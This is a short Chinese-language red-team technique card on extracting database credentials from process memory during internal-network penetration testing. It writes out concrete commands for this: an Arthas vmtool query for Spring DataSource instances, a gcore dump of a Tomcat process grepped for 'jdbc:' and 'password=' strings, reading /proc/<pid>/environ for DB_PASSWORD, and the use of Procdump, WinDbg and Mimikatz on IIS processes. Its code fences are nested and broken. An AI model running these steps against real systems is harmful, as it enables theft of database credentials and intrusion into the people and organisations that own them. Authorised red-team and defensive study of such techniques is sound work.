# Database Getkey Frommem

## 基本信息
- 分类：内网渗透
- 风险等级：未评估
- 适用场景：红队授权测试

## 技术说明
### 🕵️ 从内存和进程中提取数据库凭据
当密码被加密或只存在于运行内存中时，这是非常有效的手段。
- **Windows 平台**
- **针对 Java 应用**：用 **Arthas** 或 **BTrace**（ JVM 监控）直接查询 Spring 的 `DataSource` Bean 属性。
```bash
# 通过 Arthas 获取所有 DataSource 属性
```bash
vmtool -x 5 --action getInstances --className org.springframework.jdbc.datasource.DriverManagerDataSource
```

```
- **针对 IIS/CLR 进程**：使用 **Procdump** + **WinDbg** 或专用的 **Mimikatz** 模块抓取进程内存并搜索 Connection String。
- **Linux 平台**
- 用 `gcore` 或 `procdump` 导出数据库客户端或 Web 进程（如 `java`、`node`、`python`）的内存，再用 `strings` 搜索关键字：
```bash
```bash
gcore -o /tmp/java.dump $(pgrep -f tomcat)
```

strings /tmp/java.dump | grep -E 'jdbc:|password='
```
- 如果数据库是通过环境变量传入密码（如 `DB_PASSWORD`），直接查看 `/proc/<pid>/environ`。
---

## 注意事项
- 仅限授权环境测试